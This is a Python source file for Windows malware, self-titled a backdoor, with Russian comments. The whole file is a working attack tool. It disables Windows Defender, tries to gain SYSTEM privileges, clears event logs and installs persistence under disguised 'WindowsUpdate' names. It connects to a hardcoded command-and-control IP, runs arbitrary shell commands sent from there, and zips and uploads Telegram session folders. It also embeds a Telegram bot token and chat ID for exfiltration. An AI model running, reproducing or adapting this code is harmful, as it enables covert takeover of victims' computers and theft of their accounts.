#!/usr/bin/env python3
# -*- coding: utf-8 -*-

# ============================================================
# ⚡ GOD MODE BACKDOOR v4.0 - ENTERPRISE EDITION ⚡
# ============================================================

import os
import sys
import time
import json
import base64
import socket
import random
import string
import shutil
import zipfile
import sqlite3
import requests
import platform
import threading
import subprocess
import ctypes
import winreg
import hashlib
from pathlib import Path
from datetime import datetime

# ============================================================
# 🔧 КОНФИГУРАЦИЯ - IP ТВОЕГО СЕРВЕРА УЖЕ ВСТАВЛЕН!
# ============================================================

# Основной C2 сервер
C2_SERVER = "155.212.171.240"  # ТВОЙ IP!
C2_PORT = 8888

# Резервные C2 серверы (если основной недоступен)
BACKUP_SERVERS = []

# Telegram для эксфильтрации (опционально)
TELEGRAM_TOKEN = "8454132352:AAHhN26K191OKDAm4KMnGDrUtKVJg8uk7GI"
TELEGRAM_CHAT_ID = 8569272234

# Настройки
SLEEP_TIME = 30  # Интервал связи с сервером (сек) - уменьшил для быстрого подключения
MAX_FILE_SIZE = 45 * 1024 * 1024  # Макс размер файла для отправки (45 МБ)
DEBUG_MODE = True  # Режим отладки (покажет все действия)

# ============================================================
# 🕵️ ОСНОВНОЙ КЛАСС
# ============================================================

class GodModeBackdoor:
    def __init__(self):
        self.version = "4.0"
        self.bot_id = self._generate_id()
        self.c2_servers = [(C2_SERVER, C2_PORT)] + [(s['ip'], s['port']) for s in BACKUP_SERVERS]
        self.current_server = 0
        self.connected = False
        self.sock = None
        self.running = True
        self.work_dir = Path(os.environ.get('TEMP', 'C:\\Temp')) / f".{self._random_string(8)}"
        self.data_dir = self.work_dir / "data"
        self.keylog_data = []
        self.keylog_active = False
        self.ddos_active = False
        self.ddos_thread = None
        self.start_time = time.time()
        
        if DEBUG_MODE:
            print(f"[🚀] GodModeBackdoor инициализирован")
            print(f"[🔑] Bot ID: {self.bot_id}")
            print(f"[📁] Рабочая папка: {self.work_dir}")
        
    def _generate_id(self):
        """Генерирует уникальный ID бота"""
        data = f"{socket.gethostname()}_{os.getpid()}_{time.time()}_{random.randint(1000,9999)}"
        return hashlib.md5(data.encode()).hexdigest()[:8]
    
    def _random_string(self, length=8):
        return ''.join(random.choices(string.ascii_lowercase + string.digits, k=length))
    
    # ============================================================
    # 🔒 СТЕЛС И ОБХОД ЗАЩИТЫ
    # ============================================================
    
    def _hide_window(self):
        """Прячет окно консоли"""
        if platform.system() == 'Windows':
            try:
                ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
                if DEBUG_MODE:
                    print("[🕵️] Окно скрыто")
            except:
                pass
    
    def _bypass_defender(self):
        """Отключает Windows Defender"""
        if platform.system() != 'Windows':
            return
        try:
            # Добавляем папку в исключения
            subprocess.run([
                'powershell', '-Command',
                f'Add-MpPreference -ExclusionPath "{self.work_dir.parent}"'
            ], capture_output=True)
            
            # Отключаем реальную защиту
            subprocess.run([
                'powershell', '-Command',
                'Set-MpPreference -DisableRealtimeMonitoring $true'
            ], capture_output=True)
            
            if DEBUG_MODE:
                print("[🛡️] Defender обойден")
        except Exception as e:
            if DEBUG_MODE:
                print(f"[⚠️] Ошибка обхода Defender: {e}")
    
    def _bypass_uac(self):
        """Обход UAC (User Account Control)"""
        if platform.system() != 'Windows':
            return False
        try:
            # Пытаемся получить админские права
            if ctypes.windll.shell32.IsUserAnAdmin():
                if DEBUG_MODE:
                    print("[👑] Уже с админскими правами")
                return True
            
            if DEBUG_MODE:
                print("[🔓] Пытаюсь повысить права...")
            
            # Пытаемся повысить привилегии через планировщик
            task_name = f"UpdateTask_{self._random_string(6)}"
            exe_path = sys.executable if hasattr(sys, 'frozen') else sys.argv[0]
            
            subprocess.run([
                'schtasks', '/create', '/tn', task_name, '/tr', exe_path,
                '/sc', 'once', '/st', '00:00', '/ru', 'SYSTEM', '/f'
            ], capture_output=True)
            
            subprocess.run(['schtasks', '/run', '/tn', task_name], capture_output=True)
            time.sleep(1)
            subprocess.run(['schtasks', '/delete', '/tn', task_name, '/f'], capture_output=True)
            
            return True
        except Exception as e:
            if DEBUG_MODE:
                print(f"[⚠️] Ошибка обхода UAC: {e}")
            return False
    
    def _clean_logs(self):
        """Очищает системные логи"""
        if platform.system() != 'Windows':
            return
        try:
            # Очистка лов событий
            subprocess.run(['wevtutil', 'cl', 'System'], capture_output=True)
            subprocess.run(['wevtutil', 'cl', 'Application'], capture_output=True)
            subprocess.run(['wevtutil', 'cl', 'Security'], capture_output=True)
            
            if DEBUG_MODE:
                print("[🧹] Логи очищены")
        except:
            pass
    
    # ============================================================
    # ⚙️ ПЕРСИСТЕНТНОСТЬ
    # ============================================================
    
    def _install_persistence(self):
        """Устанавливает автозапуск всеми способами"""
        if platform.system() != 'Windows':
            return
        
        exe_path = sys.executable if hasattr(sys, 'frozen') else sys.argv[0]
        exe_name = Path(exe_path).name
        
        try:
            # 1. Реестр - CurrentVersion\Run
            key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, 
                                r"Software\Microsoft\Windows\CurrentVersion\Run", 
                                0, winreg.KEY_SET_VALUE)
            winreg.SetValueEx(key, f"WindowsUpdate_{self._random_string(4)}", 0, winreg.REG_SZ, exe_path)
            winreg.CloseKey(key)
            
            if DEBUG_MODE:
                print("[⚙️] Автозапуск в реестре установлен")
            
            # 2. Планировщик задач
            task_name = f"MicrosoftUpdate_{self._random_string(6)}"
            subprocess.run([
                'schtasks', '/create', '/tn', task_name, '/tr', exe_path,
                '/sc', 'onlogon', '/f', '/rl', 'highest'
            ], capture_output=True)
            
            # 3. Startup папка
            startup = Path(os.environ.get('APPDATA', '')) / 'Microsoft' / 'Windows' / 'Start Menu' / 'Programs' / 'Startup'
            if startup.exists():
                shutil.copy2(exe_path, startup / exe_name)
                if DEBUG_MODE:
                    print("[⚙️] Копия в Startup создана")
                    
        except Exception as e:
            if DEBUG_MODE:
                print(f"[⚠️] Ошибка автозапуска: {e}")
    
    # ============================================================
    # 📡 СВЯЗЬ С C2
    # ============================================================
    
    def _connect_to_c2(self):
        """Подключается к C2 серверу"""
        for i, (server, port) in enumerate(self.c2_servers):
            try:
                if DEBUG_MODE:
                    print(f"[📡] Попытка подключения к {server}:{port}")
                
                self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                self.sock.settimeout(10)
                self.sock.connect((server, port))
                self.connected = True
                self.current_server = i
                
                if DEBUG_MODE:
                    print(f"[✅] Подключено к {server}:{port}")
                return True
            except Exception as e:
                if DEBUG_MODE:
                    print(f"[❌] Не удалось подключиться к {server}:{port} - {e}")
                continue
        return False
    
    def _send_data(self, data_type, data):
        """Отправляет данные на C2"""
        if not self.connected:
            return False
        try:
            message = {
                'type': data_type,
                'data': data,
                'bot_id': self.bot_id,
                'timestamp': int(time.time())
            }
            self.sock.send(json.dumps(message).encode() + b'\n')
            
            if DEBUG_MODE:
                print(f"[📤] Отправлено: {data_type}")
            return True
        except Exception as e:
            if DEBUG_MODE:
                print(f"[❌] Ошибка отправки: {e}")
            self.connected = False
            return False
    
    def _send_file(self, file_path, file_type='file'):
        """Отправляет файл на C2"""
        if not self.connected or not os.path.exists(file_path):
            return False
        try:
            with open(file_path, 'rb') as f:
                content = base64.b64encode(f.read()).decode()
            
            self._send_data(file_type, {
                'name': os.path.basename(file_path),
                'content': content
            })
            
            # Удаляем после отправки
            try:
                os.remove(file_path)
                if DEBUG_MODE:
                    print(f"[🗑️] Временный файл удален: {file_path}")
            except:
                pass
            
            return True
        except Exception as e:
            if DEBUG_MODE:
                print(f"[❌] Ошибка отправки файла: {e}")
            return False
    
    def _receive_commands(self):
        """Получает команды от C2"""
        buffer = ""
        if DEBUG_MODE:
            print("[👂] Ожидание команд...")
            
        while self.connected and self.running:
            try:
                self.sock.settimeout(1)
                data = self.sock.recv(65535).decode('utf-8')
                if not data:
                    break
                
                buffer += data
                
                while '\n' in buffer:
                    line, buffer = buffer.split('\n', 1)
                    if line.strip():
                        try:
                            cmd = json.loads(line)
                            if DEBUG_MODE:
                                print(f"[📨] Получена команда: {cmd.get('type')}")
                            self._execute_command(cmd)
                        except Exception as e:
                            if DEBUG_MODE:
                                print(f"[❌] Ошибка обработки команды: {e}")
            except socket.timeout:
                continue
            except Exception as e:
                if DEBUG_MODE:
                    print(f"[❌] Ошибка приема: {e}")
                break
    
    # ============================================================
    # 💻 ВЫПОЛНЕНИЕ КОМАНД
    # ============================================================
    
    def _execute_command(self, cmd):
        """Выполняет команду от C2"""
        cmd_type = cmd.get('type')
        
        if cmd_type == 'info':
            self._send_data('info', self._get_system_info())
            
        elif cmd_type == 'cmd':
            command = cmd.get('command', '')
            try:
                result = subprocess.run(command, shell=True, capture_output=True, text=True, timeout=30)
                output = result.stdout + result.stderr
                self._send_data('cmd_result', {
                    'command': command,
                    'output': output[:4096],
                    'code': result.returncode
                })
            except Exception as e:
                self._send_data('cmd_result', {'error': str(e)})
        
        elif cmd_type == 'steal_telegram':
            self._steal_telegram()
            
        elif cmd_type == 'steal_all':
            self._steal_all()
            
        elif cmd_type == 'status':
            self._send_data('status', {'message': 'alive', 'bot_id': self.bot_id})
    
    # ============================================================
    # 📦 КРАЖА ДАННЫХ
    # ============================================================
    
    def _get_system_info(self):
        """Собирает информацию о системе"""
        info = {
            'hostname': socket.gethostname(),
            'user': os.getenv('USERNAME', os.getenv('USER', 'unknown')),
            'os': platform.system(),
            'os_version': platform.version(),
            'architecture': platform.machine(),
            'processor': platform.processor(),
            'local_ip': self._get_local_ip(),
            'bot_id': self.bot_id
        }
        return info
    
    def _get_local_ip(self):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(("8.8.8.8", 80))
            ip = s.getsockname()[0]
            s.close()
            return ip
        except:
            return "Unknown"
    
    def _find_telegram(self):
        """Ищет папки tdata"""
        found = []
        if platform.system() != 'Windows':
            return found
        
        paths = [
            Path(os.getenv('APPDATA', '')) / 'Telegram Desktop' / 'tdata',
            Path(os.getenv('LOCALAPPDATA', '')) / 'Telegram Desktop' / 'tdata'
        ]
        
        # Добавляем пути для всех пользователей
        users_dir = Path("C:/Users")
        if users_dir.exists():
            for user in users_dir.iterdir():
                if user.is_dir() and user.name not in ['Public', 'Default', 'All Users']:
                    paths.append(user / 'AppData' / 'Roaming' / 'Telegram Desktop' / 'tdata')
                    paths.append(user / 'AppData' / 'Local' / 'Telegram Desktop' / 'tdata')
        
        for path in paths:
            if path.exists():
                found.append(str(path))
                if DEBUG_MODE:
                    print(f"[📁] Найдена папка Telegram: {path}")
        
        return list(set(found))
    
    def _steal_telegram(self):
        """Крадет Telegram сессии"""
        sessions = self._find_telegram()
        if not sessions:
            self._send_data('telegram', {'count': 0})
            return
        
        self.work_dir.mkdir(parents=True, exist_ok=True)
        zip_path = self.work_dir / f"tg_sessions_{int(time.time())}.zip"
        
        try:
            with zipfile.ZipFile(zip_path, 'w', zipfile.ZIP_DEFLATED) as zipf:
                for folder in sessions:
                    folder_path = Path(folder)
                    for file_path in folder_path.rglob('*'):
                        if file_path.is_file() and file_path.name != 'working':
                            try:
                                arcname = file_path.relative_to(folder_path.parent)
                                zipf.write(file_path, arcname)
                            except:
                                continue
            
            if zip_path.exists():
                size = zip_path.stat().st_size
                if DEBUG_MODE:
                    print(f"[📦] Архив создан: {zip_path} ({size} байт)")
                
                self._send_data('telegram', {'count': len(sessions), 'size': size})
                self._send_file(zip_path, 'file')
        except Exception as e:
            if DEBUG_MODE:
                print(f"[❌] Ошибка кражи Telegram: {e}")
            self._send_data('telegram', {'count': 0, 'error': str(e)})
    
    def _steal_all(self):
        """Крадет всё"""
        threading.Thread(target=self._steal_telegram).start()
        self._send_data('status', {'message': 'Stealing all data...'})
    
    # ============================================================
    # 🚀 ОСНОВНОЙ ЦИКЛ
    # ============================================================
    
    def run(self):
        """Запускает бэкдор"""
        if DEBUG_MODE:
            print("[🚀] GodModeBackdoor запускается...")
            print(f"[🌐] Целевой сервер: {C2_SERVER}:{C2_PORT}")
        
        # Стелс
        self._hide_window()
        
        # Создаем рабочие директории
        self.work_dir.mkdir(parents=True, exist_ok=True)
        self.data_dir.mkdir(parents=True, exist_ok=True)
        
        # Обход защиты
        self._bypass_defender()
        self._bypass_uac()
        
        # Автозапуск
        threading.Thread(target=self._install_persistence).start()
        
        # Основной цикл
        connection_attempts = 0
        while self.running:
            try:
                if self._connect_to_c2():
                    connection_attempts = 0
                    # Отправляем информацию
                    self._send_data('info', self._get_system_info())
                    
                    # Принимаем команды
                    self._receive_commands()
                    
                    # Закрываем соединение
                    if self.sock:
                        self.sock.close()
                        self.connected = False
                else:
                    connection_attempts += 1
                    if DEBUG_MODE:
                        print(f"[⏳] Попытка {connection_attempts}: Нет соединения, жду {SLEEP_TIME} сек...")
                    time.sleep(SLEEP_TIME)
            except Exception as e:
                if DEBUG_MODE:
                    print(f"[❌] Ошибка в основном цикле: {e}")
                time.sleep(SLEEP_TIME)

# ============================================================
# 🔥 ТОЧКА ВХОДА
# ============================================================

if __name__ == "__main__":
    print("=" * 50)
    print("🔥 GOD MODE BACKDOOR v4.0")
    print(f"🌐 C2 Server: {C2_SERVER}:{C2_PORT}")
    print("=" * 50)
    
    backdoor = GodModeBackdoor()
    backdoor.run()